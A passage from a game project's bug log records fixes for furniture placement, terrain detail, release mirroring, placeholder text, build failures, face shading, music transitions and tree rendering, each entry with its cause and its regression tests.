  - New files: `UMask=0077` in a drop-in, `scripts/systemd-dropins/humanity-relay-owner-only.conf`, which `scripts/server-files.txt` installs on every server as `/etc/systemd/system/humanity-relay.service.d/owner-only.conf` (`install-server-files.sh` runs `daemon-reload` when it changes a unit), so the hand-edited unit on united-humanity.us is not rewritten; and in the unit `scripts/provision-vps.sh` writes and the one `docs/admin/SELF-HOSTING.md` gives. The relay's sealed backups and a restore's plain copy are written 0600 by the relay itself too (`backup_crypto.rs` through `owner_only::write`), for a server run without the unit.
- **How it reaches the servers**: united-humanity.us at the next deploy that changes Rust (this one does): the deploy installs the drop-in before it restarts the relay, which then starts under the umask and tightens what is there. public.guide: the follower updates to the release (the relay's start tightens the files) and installs the drop-in after it, which takes effect at the relay's next restart. No one-time command is needed. The check, read-only, on each server after that: `stat -c '%a %n' /opt/Humanity/data/relay.db* /opt/Humanity/data/*.key /opt/Humanity/data/backups; systemctl show humanity-relay -p UMask` (600 for the files, 700 for the folder, `UMask=0077`).
- **Held by** `scripts/tests/owner-only-unit.test.js` (red against the tree before the fix: no drop-in, no list line, no `UMask=` in either unit, and `run_relay` called nothing) and `src/relay/owner_only.rs`'s tests (which files the start tightens and which it leaves alone, on every system; the modes themselves where unix permissions exist, which no CI job runs today: `verify.yml` only compiles the relay).

## BUG-286: every Kenney furniture model in the home was drawn from its corner, up to 1.3 m from its own placement, label and collision (FIXED 2026-11-09, found 2026-11-09)

**Found by** the NVIDIA SimReady homestead sweeps (2026-11-09, `docs/design/simready-props.md` section 13): a mug, bowl and jug placed on the kitchen's dining table at its row's position sat in the air beside the drawn table. The Kenney furniture (`assets/models/furniture/`) is authored with its origin at a CORNER (the table's footprint runs x -0.84..0, z 0..0.45 before the fit), and the machine model paths (`AssetManager::parse_gltf_mesh_fit_height` for the world load, `build_machine_bodies` for every rebuild) only scaled a model to its row's height (v0.1324), so every piece stood offset by half its footprint, about 0.8 m and 0.9 m for the double bed, from where its row, its label, its pick volume, its collision and the Furniture detail setting's Boxes level put it; rotation turned it about the corner. The dining room's chairs stood off to one side of their table.
- **Fixed**: `GltfCpuMesh::centre_footprint` moves a model's x/z extent onto its origin, base untouched, and `fit_for_machine` (scale to height, then centre) is what both machine paths call (`src/assets/mod.rs`, `src/engine/home_meshes.rs`). Models authored centred (the SimReady props) are unchanged; every Kenney piece moves to where its row always said it was, and the Boxes and Full levels now draw the same furniture in the same place.
- **Held by** `gui::crossing_tests::assets::every_modelled_machine_in_the_home_is_drawn_centred_on_its_placement` (every modelled machine in the shipped home centred within 1 cm after the fit; red against the fit that only scaled: "machine bed: footprint centred 0.765 m, 0.900 m from its placement"; it also requires that some model was authored off-centre, so it cannot pass by checking nothing).

## BUG-287: an empty earth_tiles folder switches the terrain to tile-tier depth with no tiles, so the operator's ground is not the players' (FIXED 2026-11-09, found 2026-11-09)

**Found by** the whole-Earth maps rung 1 agent (2026-11-09) while measuring coasts with the `shore_probe` gate (docs/design/whole-earth-maps.md 5.5). Not operator-reported.
- **The defect.** `TerrainTiles::tier_installed` (`crates/humanity-terrain/src/terrain_tiles.rs`) is true when `data/planets/earth_tiles` merely EXISTS (`self.dir.is_dir()`), and lib.rs gives the patch tree `TILE_MAX_PATCH_DEPTH` (20, about 0.4 m triangles) instead of `MAX_PATCH_DEPTH` (13, about 54 m) whenever it is. The main checkout's `data/planets/earth_tiles` exists and is empty (made 2026-08-16), so the operator's game, which reads `C:\Humanity\data`, draws Earth to depth 20 over the 5.5 km grid with no tile in it. A release archive cannot carry an empty folder (version control does not keep one), so every player, every worktree and every rig without the folder draws to depth 13. Two different grounds from one build.
- **Measured** with the same build and the same vantages, the folder absent and then present: walk depth 13 against 20 at Silverdale (18 and 19 at Dover and Norderney). At the Silverdale waterfront with the shore taper switched off (`HUMANITY_SHORE_TAPER=0`), depth 13 stays a gentle ramp (the steepest 10 m inland rises 1.45 m) while depth 20 has an 8.4 m step within 10 m at the waterline: a wall the operator can see and a release build cannot. Sweeps `.probe-rig/sweeps/20261109-124159` and `-124533` in the rung's worktree; the vantages' `_red` notes carry both readings.
- **The fix** is a decision: count the tier installed only when a tile file is present (scan the folder once at start, or treat a folder with no `.bin` as absent), so the operator's game draws what players draw; or, if depth 20 over the base grid is wanted, decide it on purpose (its own setting, its cost measured) rather than by a folder's existence. Either way delete the empty folder from the main checkout, or the operator keeps a different ground until the code changes.
- **Held meanwhile** by nothing; the shore probe's readout records `tile_tier` and `walk_depth`, so any coast reading says which ground it measured.
- **Fixed 2026-11-09** by the orchestrator, taking the first branch of the decision above (the operator's game draws what players draw): `TerrainTiles::new` reads the folder once and `tier_installed` is true only when it held a tile file (`*.bin`) or a tile is resident. The empty folder in the main checkout is now harmless and was left alone. Test `an_empty_tile_folder_is_not_an_installed_tier` (missing folder, empty folder, a stray non-tile file, then a tile file), seen red on the old check: "an empty tile folder counted as an installed tier".

## BUG-288: the release's "Upload binaries to VPS" step hangs, so the server's download page lags the release (FIXED in the repo 2026-11-09, reaches the server when the orchestrator installs the script, or with the first deploy after the merge; found 2026-11-09)

**Found by** the orchestrator during the v0.1552.0 release (2026-11-09). Not operator-reported.
- **What happened.** In `build-desktop.yml`'s mirror job, `appleboy/scp-action@v0.1.7` sat in "Upload binaries to VPS" for 1 h 42 min (started 14:35:52 UTC) despite its `command_timeout: 15m`, and again on a re-run; the target folder was never created on the server. Disk was fine (47% used) and SSH from here worked. The runner's connections showed on the server as established with data queued (`ss`), and a long download from the server to GitHub's CDN slowed to 168 KB/s on its first connection while a fresh connection got 5.3 MB/s: a degraded network path between the server and GitHub/Azure, which a single long transfer does not survive.
- **Worked round 2026-11-09:** cancelled the run, backed up `/var/www/humanity/releases/manifest.json` to `/root/releases-manifest.json.2026-11-09.bak`, had the server fetch the 14 files from the GitHub release itself into a staging folder (`curl -C -` with `--speed-limit 500000 --speed-time 20` and retries, which aborted and resumed seven crawling connections), checked all 14 SHA-256 against GitHub's published digests (all match), moved the folder into place and ran `/usr/local/bin/regen-releases-manifest`. The public manifest lists v0.1552.0 with 14 assets and the Windows exe answers 200 with the right size. The Actions run shows as cancelled.
- **Proposed fix:** replace the scp upload with a server-side pull: the ssh step runs a provisioned script (in `scripts/provision-vps.sh`, like `regen-releases-manifest`) that downloads the tag's assets from the GitHub release with resume, a stall limit and retries, checks each against the release's digests, and only then moves the folder into place and regenerates the manifest. It also stops sending 4 GB per release over the runner's link. A `timeout-minutes` on the job bounds any future hang.
- **Fixed in the repo 2026-11-09** as proposed. `scripts/vps/humanity-mirror-release` (Python 3 standard library: the API answer is JSON and the server has no jq; the server already runs Python 3.11 for the manifest script) lists the release's assets through the GitHub API (two requests a run, no token; a used-up rate limit is exit 5 with the time it resets), takes the 14 files the mirror has always held by pattern (each platform's program, `.tar.gz` and `.zip`, the data archive and the data manifest; not the relay or its `.sha256`, not files added later, each skipped one named), and refuses a release that is not complete or lacks a SHA-256 digest (exit 4). It fetches into a hidden `<releases>/.<tag>.partial/` with Range resume, dropping any connection that stays under 500 KB/s for 20 s or goes silent that long and resuming on a fresh one (30 connections a file), checks every file's size and SHA-256 against the API's `digest`, and only when all match sets them 644 (the folder 755, whatever the session's umask) and renames the folder into place, then runs `regen-releases-manifest`. A rerun skips verified files; it never deletes or changes a published folder (one that does not match is named and left alone, exit 7); two runs take turns on a lock; each outcome has its own exit code and a last `RESULT` line. The staging name starts with a dot because the disk guard's retention (`ls -1d releases/v*`) and nginx's folder listing already skip dot names, and `regen-releases-manifest` now skips them too (and any `*.partial`): before this, a staging folder left by a run that did not finish would have been listed in the public manifest as a release.
  - **The workflow:** `build-desktop.yml`'s mirror job is one `appleboy/ssh-action` step running `humanity-mirror-release --max-minutes 50 "$TAG"` (the tag passed through `envs`), with `command_timeout: 55m` and the job's `timeout-minutes: 60`; its `needs:` and `if:` are unchanged. The artifact download to the runner, the scp step and the separate regen step are gone, and so is `bundle-data`'s `humanity-data` artifact, which existed only for the scp.
  - **Installed** to `/usr/local/bin/humanity-mirror-release` by `scripts/server-files.txt` (so every deploy installs it, with the updated manifest script) and `scripts/provision-vps.sh` (which now also makes `/var/www/humanity/releases`). `.gitattributes` keeps `scripts/vps/*` LF. Rerun by hand: `ssh humanity-vps "humanity-mirror-release v0.X.Y"` (docs/ai/release.md, "The server's copy of each release"; docs/INCIDENT-PLAYBOOK.md, "The download page lags a release").
  - **Held by** `scripts/tests/mirror-release.test.js` (in `just rig-tests`): the real script under Python against a fake GitHub on 127.0.0.1 that pages the asset list and serves through a redirect with Range, making files stall, crawl, arrive corrupt, close early or ignore Range, plus the real manifest script on a scratch folder; each case seen red against a broken copy (the comments say which). `HOS_MIRROR_LIVE=1` adds a dry run against the real v0.1552.0 release, which fetches the listing and the 305,320-byte data manifest only (passed 2026-11-09: 14 files, 4.5 GB, relay and `.sha256` skipped, the manifest's SHA-256 matched).
- **Live on humanity-vps 2026-11-09:** the deploy of c62f96da1 installed `/usr/local/bin/humanity-mirror-release` and the updated `regen-releases-manifest`; run against the hand-mirrored v0.1552.0 it answered "RESULT: ok: already published and verified (14 files, 4.5 GB); manifest rebuilt" (exit 0), downloading nothing. The next tag is the first to use it in the workflow.
- **First workflow run, v0.1553.0 (2026-11-09):** the script worked as designed but ran out of its 50 minutes with 11 of the 14 files (5.3 GB in all) verified ("RESULT: failed (exit 1): ran out of time (--max-minutes 50) fetching HumanityOS-macos-x64.tar.gz; the staging folder is kept"), because one connection from the server to GitHub's CDN measured about 1 MB/s (1.0 MB/s for a 540 MB archive, up to 2.8 MB/s at a fresh start); the estimate of "about 15 minutes" had assumed the 5.3 MB/s of one fresh connection. Resumed by hand: it skipped the 11 files already verified and finished the last 3 in 9m35s ("RESULT: ok: published 14 files (5.3 GB; 3 fetched now) in 9m35s; manifest rebuilt"), and united-humanity.us/releases/manifest.json listed v0.1553.0 with its 14 files. Fixed the same evening: `--parallel N` (default 4) fetches four files at once, largest first, each with its own connection budget, the log one line at a time; test `--parallel fetches several files at once, and --parallel 1 one at a time`, seen red with the pool pinned to one worker ("four files are fetched at once: 1").

## BUG-289: Settings > Gameplay > Walking pace says "you walk at {rw} metres a second" instead of the speed (FIXED 2026-11-09, found 2026-11-09)

**Found by** the character animation rung 2a agent while adding the crouch to the same description: the words in data/i18n/en.json wrote their placeholders as single-braced names, while the filler that puts each mode's speeds in (`humanity_core::i18n::fill`, through `tf`) reads only double-braced ones, so the four speeds were never filled in and the description showed the names. The only single-braced placeholders in the file.
- **Fixed**: the description's placeholders are double-braced (and it says C crouches), written with `node scripts/i18n-add.js --replace`.
- **Held by** `gui::pages::settings::walking_pace_hint_tests::the_walking_pace_hint_fills_in_the_speeds` (no brace left and the speeds present; red against the words as they were).

## BUG-290: the v0.1554.0 macOS and Linux builds fail on a Windows-only name in the Dev > AI page (FIXED 2026-11-10, found 2026-11-10)

**Found by** the release workflow for v0.1554.0: "Build (macos-arm64)", "(macos-x64)" and "(linux-x64)" stopped with ``error[E0433]: cannot find `job` in `ai` `` at `src/gui/pages/dev_ai.rs:148`, while Windows, the relay and the data bundle built, so the release carried Windows files only and the mirror step was skipped (the website kept offering v0.1553.0). `src/ai/job.rs` (the engine's job object) is `#[cfg(windows)]`, and the Dev page compared the priority class with `crate::ai::job::BELOW_NORMAL` unguarded. Every local gate passed because the dev host only compiles the native app for Windows, and CI compiled only the relay per push.
- **Fixed** (abe528e5d): the comparison is `cfg(windows)`; elsewhere `containment()` is None and the arm never runs. Released as v0.1554.1 for every platform.
- **Held by** Verify's new `native-linux` job (9c07a3df6): `cargo check --features native --lib --bins` on Linux on every push. Seen red on a temporary branch at v0.1554.0's tree (the same E0433 at dev_ai.rs:148), green on the fix.

## BUG-291: Settings > Graphics says the Ultra star catalogue is "~350 MB" (it is 241 MB) and that grass cover does not change how fast the game runs (FIXED 2026-11-10, found 2026-11-10)

**Found by** the graphics settings audit (the operator's rule of 2026-11-10, "Every graphics setting says what it actually changes"; `docs/design/graphics-settings.md`). Not operator-reported.
- **The defects.** The Ultra catalogue's Download button read its size from a hand-typed `StarCatalogTier::size_hint` ("~350 MB"); the release asset `stars-gaia25m.bin` is 252,662,356 bytes (241 MB as the app counts), so the button over-stated it by 109 MB. Grass ground cover's description said it "is about how the world LOOKS, not how fast it runs", while more cover means more tufts gathered, kept in video memory and drawn. Orbit rings and Constellation figures had no description at all, and the machine label sliders' description sat above them.
- **Fixed**: the download sizes come from GitHub's release records, read 2026-11-10 (`StarCatalogTier::download_bytes`: 37,412,217 and 252,662,356; `GALAXY_GLOW_ULTRA_BYTES`: 103,902,016), shown in the app's own MB; the grass claim is gone and its cost line measures the scene pass and the grass memory; every control has its description and cost line (`settings/graphics.rs`, `data/gui/graphics_settings.ron`).
- **Held by** `gui::pages::settings::graphics_tests::every_graphics_control_states_its_cost` (a control without its description and cost fails; seen red at 113 problems against the page as it stood).

## BUG-292: faces shaped with the detail sliders show banded shading, and fold into ridges at full slider values (FIXED 2026-11-11)

**Found by** the clip agent filming the v0.1556.0 face close-ups (`char-faces-female`, `char-faces-male` in scripts/clips.json, from the anim-look-face vantages): horizontal shading bands across the mouth and cheeks on a face shaped with the detail sliders, and at the vantage's full slider values the lower face folded into ridges. The clips use 0.6 of the slider values so the faces read as different rather than damaged.
- **Cause**: two, measured on the built mesh. (1) THE RIDGES, the main one: detail targets add, and the sliders that reach the same part of the face (a wider mouth, higher cheekbones, a wider chin, a fuller head) sum their movements there. No slider alone turns a body triangle over (each of the twelve at both ends: none), and at 0.6 of the values none does, but the vantage's dozen at full value turned 24 of the female skin's 8,232 triangles over around the mouth and cheeks and creased 35 edges more than 40 degrees sharper than as made, the worst by 117 (each slider alone creases an edge by at most 52): real folds and creases in the surface, which shade as bands. Values were clamped and no pair applied both ends (the brief's second suspect, refuted). (2) The first suspect was mostly refuted: the skin's normals were already worked out again from the shaped triangles, welded by base vertex; only the generated vertices (the eyes and brows, which follow a blend of base vertices) kept the base mesh's normals, up to 23.5 degrees off at full values.
- **Fix** (crates/humanity-animation/src/look.rs, `build_person`): a fold guard, `unfold_details`: wherever a body triangle, by its base vertices, faces the other way from the body as made, or an edge creases more than 60 degrees sharper than as made (above any single slider's 52), the corners' and their ring's detail movement is smoothed toward their neighbours', pass after pass (at most 32), until nothing is folded; a look that folds nothing is untouched, a look with no detail value skips it. The generated vertices now weld by their place in their own primitive and get their normals from the shaped surface like the skin. Both run inside the build, so once per look change, and every frame with the reuse switch off, as before.
- **Tests** (src/engine/animation_look_tests.rs): `the_face_sliders_at_full_value_fold_nothing` (red: "the face sliders at 1 turned 24 of 27164 body triangles over"; the first guard, the fold's corners only, still left 6; the second, turned-over triangles only, passed but the capture still showed the ridges, worst crease rise 116.9 degrees; now 0 turned over, worst rise 58.5, 21 edges over 40; red arm: the movement tripled) and `a_shaped_face_is_shaded_by_its_own_surface` (red: "worst 23.5 degrees, 30 of 15479 vertices over 10"; now 0.0; red arm: the normals as made, over 80 degrees off).
- **Cost**: 63 ms before, 73.5 ms after, a debug-profile build of a dressed person run alone (`a_persons_build_is_quick_and_its_memory_known`); release not measured. The guard gathers the moved triangles and sorts their edges on every build with a detail value; building the body's edge list once at load would remove most of it.

## BUG-293: Settings > Graphics > Room light shadows printed its placeholders, "Up to {lights} room lights..." (FIXED 2026-11-12)

- **Symptom**: every level line of Room light shadows (Simplified, Full), the card line, its memory warning and the "Now:" line showed "{lights}", "{face}", "{sun}", "{taps}", "{memory}" and the rest as written, since rung 1 of the shadow atlas shipped (2026-11-10): the words that state what each level costs said nothing.
- **Cause**: the four `graphics.local_shadows_*` words in data/i18n/en.json used `{name}`; `tf` (crates/humanity-core/src/i18n.rs `fill`) replaces `{{name}}` only and leaves anything else as written. No other word in en.json had the single-brace form.
- **Fix** (shadows rung 1b): the four words now use `{{name}}`. Guard: `i18n::tests::every_placeholder_is_double_braced` (humanity-core) fails on any English word holding a `{name}`; seen red on the four words, green after. Picture: tests/snapshots/graphics_settings.png now reads "Up to 8 room lights with shadows, each face up to 512 texels; the sun near you in 1.6 cm texels; 16 comparisons a lookup; 64 MB of video memory."

## BUG-294: the sea's backstop shell stands in the wave troughs after the sea rises (FIXED 2026-11-13)

- **Symptom** (found by reading, the reuse switch's second wave): the coarse backstop layer under the wave shell, there so a tear in the displaced surface shows water colour, can show through the troughs as flat tiles once the waves grow after the patch was built: wind rising, a storm, an ocean event pinned by the showcase.
- **Cause**: the backstop's drop under the surface (`-(live crest + 0.5 m)`, v0.1051) was baked into each patch's MESH when it was built (`build_water_patch_mesh_at`'s lift), and built patches are kept while they are drawn. A patch built under a 0.3 m crest kept its 0.8 m drop under a 3 m crest.
- **Fix** (src/engine/frame_water.rs, assets/shaders/pbr/00-bindings-vertex.wgsl): the backstop is built on the sea sphere like the wave shell, and the vertex shader lowers it by this frame's crest plus `BACKSTOP_CLEARANCE_M` (0.5 m) every frame. The kept mesh now depends on nothing that moves.
- **Tests** (src/engine/frame_water_tests.rs): `a_backstop_built_on_a_calm_day_clears_a_storms_troughs` (red: "the backstop sits 0.80 m down under a 3.0 m crest") and `the_backstop_drop_is_the_shaders`, which holds the shader's constant and branch to the CPU twin (red before the shader had them).

## BUG-295: the tree model distance and near-tree budget sliders change nothing until the player walks 12 m (FIXED 2026-11-13)

- **Symptom** (found by reading): moving Settings > Graphics' tree model distance or near-tree budget while standing still left the photoscanned and procedural near trees as they were, out to the old distance and count, until the player walked 12 m.
- **Cause**: the near-tree harvest re-runs on movement, a drawn-depth change or a density change (`humanity_terrain::near_tree_gate`); the harvest's reach (`tree_model_distance + 60 m`) and its cap (from `near_tree_budget`) size it but were not in the gate.
- **Fix**: the gate takes what a harvest is made from as one value, `HarvestInputs` (depth, density, reach, cap), kept beside the set in `EngineState::near_tree_inputs`; a reach or cap change re-harvests (`ReachChanged`), rate limited like the density so a slider drag is four harvests a second, not sixty.
- **Tests** (crates/humanity-terrain/src/near_tree_gate.rs): `a_reach_slider_move_reharvests_without_walking` (red: "the distance slider moved, parked: no harvest").

## BUG-296: the stock piles stay where a storage zone used to be after an edit that keeps the stored volume (FIXED 2026-11-13)

- **Symptom** (found by reading): the crates, sacks and barrels drawn in the storage zones are laid out in the zones' free floor; moving or shrinking a storage zone in the editor, with the same things stored, left the piles where the zone had been.
- **Cause**: the layout (`EngineState::stock_pile_cache`) was laid out again only when the stored volume changed by more than 0.01 L (src/engine/stock_piles.rs).
- **Fix**: the layout's key is the volume AND the home's edit count (`HomeDraw::edits`, bumped by every shell upload and machine rebuild), `engine::home_reuse::StockKey`; with the reuse switch off it is laid out every frame.
- **Tests** (src/engine/home_reuse.rs): `the_stock_piles_follow_an_edit_that_keeps_the_volume` (red: "an edit kept the old layout").

## BUG-297: choosing another genre took about a minute to be heard (FIXED 2026-11-13)

- **Symptom**: the operator, 2026-11-13: "I clicked to enable electro swing but, the transition was really slow, felt like it took a minute or so."
- **Cause**: two waits on a whole phrase. The playing score heard of the new genre at once but applies a genre only at its next phrase (8 to 16 bars at 56 to 64 bpm in the calm mood: 30 to 68 s), and then with synthesised stand-ins, since its own build held only the old genre's recordings; the score built for the new genre (its recordings decoded on the worker) took over only at the phrase after that, never before the playing score's second phrase. With reuse off a build was usually already in flight for the old genre: it finished, waited a phrase, played, and only then was the new genre built. Measured offline, the calm mood as shipped, electro swing chosen 3, 11, 23 and 41 s into the piece with reuse on and off: heard after 2 to 62 s, the worst 62.4 s. The cold decode of electro swing's 51 recordings, one after another, was 1569 ms in an optimised build on the loaded machine (445 ms for main's 35 on a quiet one, 2026-11-07).
- **Fix**: a genre change builds a new piece for the new genre at once and it takes over at the playing score's next BAR line, crossfading (each score's 1.5 s fade); the playing score keeps its own genres until then (no stand-ins); a build or a waiting score for genres no longer in use is dropped and the build for the genres now in use starts the moment the old one returns. The build decodes its recordings on up to four threads at once (`humanity_music::decode::decode_files`, through `SampleBank::prefetch`, which keeps nothing past the build): electro swing's 51 files in 382 ms instead of 1569 on the same loaded machine. Guard: `engine::music::runtime_tests::a_genre_change_is_heard_within_seconds` (a score PLAYING electro swing at half its level within 6 s of the choice, eight moments, reuse on and off); seen red at the worst 62.4 s, green at the worst 3.2 s (1.3 to 3.2 s: the next bar line, then the fade to half level).

## BUG-298: standing up from a chair tucked under a desk or a table wedges the player between the two (FIXED 2026-11-13)

- **Symptom**: found by the furniture follow-ups agent, 2026-11-13, once the player stopped at furniture (`Footprint::walls` beside the shut doors in src/lib.rs): getting up from chair_5 (under desk_1 in the family home's study) or chair_22, the body landed where the chair's row says to stand and the furniture's collision pushed it out, possibly wedged between the desk and the chair.
- **Cause**: every seat stood its sitter up at its row's `approach` (data/characters/interactions.ron, 0.62 m in front of a chair), wherever the seat was placed. A chair tucked under a desk or a table has that point inside the table or in a gap narrower than the body: chair_5's front is 0.40 m from desk_1's edge and the body is 0.60 m across. Over the 182 seats of the six shipped homes more than 55 stood the body up inside furniture: every dining chair of the ship's mess halls in every home that merges the ship ("0.420 m into mess_table_1's footprint"), the desk chairs, and a bed's edge against a wall.
- **Fix**: sitting at a seat whose approach is crowded plans it (`engine::interact::plan_seat`): the chair is pulled out its row's new `pull_out_m` (0.40 m for the chair) back along its own +Z when its box has room there, drawn there while sat on (`InteractRuntime::chairs`, through `home_meshes::push_home_machines`; its footprint follows in `crowd_walk::refresh_furniture`), and pushed back in over 0.5 s once the player is up (the row's `tuck_after`; false leaves it out). The body walks to and stands up to the nearest point to the approach, of a grid laid along the way the seated person faces, that stands clear of every footprint (the chair both out and back in), of the walls, and is reached from the seat without crossing a wall; a seat with no room behind it is not moved and the point is found the same way. A seat whose approach is already clear is sat at exactly as before. Guards: `engine::crowd_walk::tests::getting_up_from_every_shipped_seat_stands_clear_of_the_furniture` (every seat of every shipped home on its own plot; red with the row's approach as above, and red at "2 of 182" for couch_1's middle seat with the grid only 0.9 m to each side) and `a_tucked_chair_is_pulled_out_to_sit_on_and_pushed_back_in_after` (red with the chair not pushed back in: "1 s after getting up the chair is drawn Vec3(0.4, 0.0, 0.0) off its placement").

## BUG-299: a piece changed when another genre file was added (FIXED 2026-11-13)

- **Symptom**: adding `data/music/genres/deep_dubstep.ron` (2026-11-13, the electronic genres) changed every electro swing piece: the same seed played another form, other chords and other riffs, so a favourite kept on the Music page (a genre and a seed) would have sounded different after any new genre file, a community genre included. Seen as electro swing's tempo test, which picks a seed by its lead voice, landing on another piece ("the kick says 197.4 bpm, the genre says 128").
- **Cause**: a piece's draws were keyed by the genre's INDEX in the list of genre files (sorted by name): the form (`Piece::choose_form`), the riffs (`0x707 + dominant`) and each section's chords (`harmony_id = harm_src`), and a mood's harmony by the mood's index. A file sorting in front shifted every index after it.
- **Fix**: each genre and mood carries a seed key, the FNV-1a hash of its id (`resolved::id_key`), and those draws are keyed by it. Every piece changed once with the fix (nobody keeps favourites yet). Guard: `tests_piece::a_piece_never_depends_on_its_genres_place_in_the_list` (electro swing seed 20261113 plays the same form, chords and riffs with a copy of lo-fi sorted in front of it); red with the key back at the index: "electro swing seed 20261113 took another form with a genre in front of it".
- **Found with it**: the re-seeded pieces showed that the ship's own genre's ABAB form repeated over two minutes note for note the first time through (its sections run 8 or 16 bars at about 60 bpm, so A and B together can outlast the hour test's two-minute window): `an_hour_of_pieces_repeats_no_two_minute_stretch` caught "mothership_calm, one piece: the two minutes from 135.4 s repeat the two minutes from 0.0 s". The genre's forms are now AABA, ABAC and ABCA (`data/music/genres/mothership_calm.ron`); lo-fi's and electro swing's ABAB stay, their A and B together lasting under a minute.

## BUG-300: with the reuse switch off no window screenshot is ever taken (FIXED 2026-11-14)

- **Symptom**: found by the reuse switch's part B sweep, 2026-11-14: `HUMANITY_NO_REUSE=1 node scripts/probe-sweep.js` captured 0 of 5 vantages, every one "FAILED: screenshot: null" (the request was never answered in 60 s), at the ocean (57 ms frames) as at the home.
- **Cause**: a window capture resets temporal anti-aliasing and waits for `taa::SETTLE_FRAMES` (16) resolved frames (`engine::ipc::poll_screenshot_request`, the deterministic capture). With the reuse switch off TAA keeps no history (`taa::history_kept`), so every frame resets the settle count to 0 and the 16 never arrive: the two reuse-switch features, built side by side the same day, disagreed at the seam.
- **Fix**: a window capture waits for the settle only while TAA AND reuse are on (`engine::ipc::capture_waits_for_taa`): with reuse off every frame already stands alone, so it is taken at once. Guard: `engine::ipc::capture_reuse_tests::with_reuse_off_a_window_capture_does_not_wait_for_history` (red with the wait asked of `taa_on` alone).

## BUG-301: no tree card drew without the tile tier, so no release ever had a card stage, and from BUG-287 on no dev boot either (FIXED 2026-11-14, found 2026-11-14)

**Found by** the temporal anti-aliasing rung 1b agent (2026-11-14): no far tree card (the patch-baked sprite cards, type 12's card branch in `fs_terrain`) drew at the Fuji forest vantages in any arm, Off included, so the rung's card dissolve could not be judged. Not operator-reported.
- **Symptom**: behind the near 3D models (out to about 93 m at the rig's settings) the forest simply ended: every capture of `fuji-forest-ground` showed a bare slope, and with the models pushed in (budget 16, model distance 30) the whole slope was bare. verify-runtime passed every one of those captures, because no check looked at whether the card stage drew anything.
- **Cause**: the cards are baked into terrain patches at depth >= `TREE_MIN_DEPTH` (15, about 215 m patches) and nowhere else, and the selection's depth cap without the 460 m tile tier is `MAX_PATCH_DEPTH` (13). So a game without the tile tier had no card stage at all. A release never carries the tiles, so **no release ever drew a far tree card**; the only sessions that did were the main checkout's (the operator's game and its rig), where an empty `data/planets/earth_tiles` folder counted as the tier and raised the cap to 20. BUG-287's fix (da35a4876, 2026-11-09) made that folder count as absent, and from then on the main checkout drew depth 13 too. The far-trees reach test had even written the gap down as a fact ("a base-only planet caps at MAX_PATCH_DEPTH = 13, two levels short of TREE_MIN_DEPTH, so it has no cards ever") and tested only the tile tier's cap.
  - **Proved by a counter** (new, below): the card stage's red twin (showcase `card_floor` "0", which leaves the selection exactly as it was) read 0 cards carried by 0 card patches of 3,111 drawn, deepest drawn patch 13, and the effective card cutoff pulled down to its 100 m floor because the measured card reach was 0.
  - **And by the history**: the share of dark-green tree pixels in the far-slope band of every verify-runtime capture of `fuji-forest-ground` (`.probe-rig/verify/sweeps`, 2560 x 1387) was 39.9% in every run from 2026-10-21 through `20261109-065449` (UTC) and 4.3 to 4.5% in every run from `20261109-135846` on, at identical graphics settings. The only change to the terrain's depth cap in that window is da35a4876.
- **Fix**: `humanity_terrain::tree_card_stage::CardFloor`, passed as `ChunkParams::card_floor` (built by `engine/tree_card_stage.rs` `floor_for` from the "Tree silhouette distance" request, on a breathable world with the forest slider above 0): `max_depth_for` raises the cap to 15 for every patch whose nearest point lies within the card distance. The screen error still decides each split and the leaf budget still binds, and `far_trees::effective_card_far_m` still pulls the cutoff back to the reach really built. Past the card distance the cap is the planet's own. The parked-selection skip re-walks when the floor changes (`ChunkState::last_sel_card_floor`). The tile tier's deeper cap is untouched. The card distance's hint now says the ground is built finer out to it too.
  - **After**, floor on, cards in the kept window of cards carried: `fuji-forest-ground` 61,579 of 121,491 in 428 card patches of 3,072 drawn, deepest 15, hide radius 93 m (verify-runtime `.probe-rig/verify/sweeps/20261114-121234`); `fuji-forest-hillside` 63,627 of 109,175 (385 patches); the new `fuji-forest-far` 47,156 of 85,306 (301); the new `black-forest-far` 40,962 of 58,717 (266). Captures in the agent's scratchpad (`fc-sweep/`, `fc-sweep2/`, `fc-ab/`).
  - **Cost**, same boot, same park, medians of three floor-on and three floor-off arms under Temporal, RTX 4070 at 2560 x 1387 (the CPU columns were contaminated by other sessions' builds and are not quoted): the world surface pass `gpu.celestial` +9.7 ms at `fuji-forest-ground` (22.4 against 12.7), +7.3 at `fuji-forest-far` (13.9 / 6.6), +10.2 at `fuji-forest-hillside` (17.7 / 7.5), +8.9 at `black-forest-far` (15.4 / 6.4); the sun shadow pass `gpu.shadow` +1.4 to +2.2 ms (the cards cast). That is the cost the dev rigs carried with the stage before 2026-11-09 (frame-cost-arc measured `fuji-forest-ground` `gpu.celestial` at 17.7 to 21.4 ms with it), and it is where a card-stage performance pass would start; the 12.5 ms the rung 1b table quotes for that vantage is the frame without any card.
  - **The rung 1b dissolve, judged now**: at `fuji-forest-far` the cards thin out over the last tenth of the card distance under Temporal and keep full density to a hard edge at Off (crop `fc-far-end-taa-vs-off.png`), and the dissolve is still: the second and third of three consecutive captures differ there by a mean of 0.07 codes (0.00% of pixels over 8) under Temporal against 0.08 (0.06 to 0.10%) at Off. The rig parks the camera, so this is a still camera's consecutive frames, not a moving one's.
- **Found with it**: the counter's first cut measured each patch from its anchor, which sits on the sea-level sphere, so at Fuji (ground about 1.3 km up) every card patch read past the far cutoff from a camera 600 m over it and the window count was 0 over a full forest. It measures from the patch's ground now (the anchor's direction at the middle of its measured radial band). The first cut also read the hide radius before the near trees set it for the frame (lib.rs resets it to 0 first), so it reported 0 m; it is taken after them now and reads 93 m at `fuji-forest-ground`.
- **Held by**:
  - `tree_card_stage::tests::a_game_without_the_tile_tier_still_has_a_card_stage` (a base-only selection with the floor the frame loop builds draws depth-15 ground out to the card distance and no deeper; red before `max_depth_for` applied the floor: "a base-only game drew no depth-15 ground, so it has no tree card stage; deepest drawn 13, card reach 0 m"), `the_floor_is_off_where_no_tree_can_stand_and_never_lowers_a_cap`, `the_tally_counts_the_cards_the_draw_list_carries` (red on the anchor distance: "a card patch on high ground counted out of the window"), and the engine's `the_showcase_pin_turns_the_floor_off_and_on`.
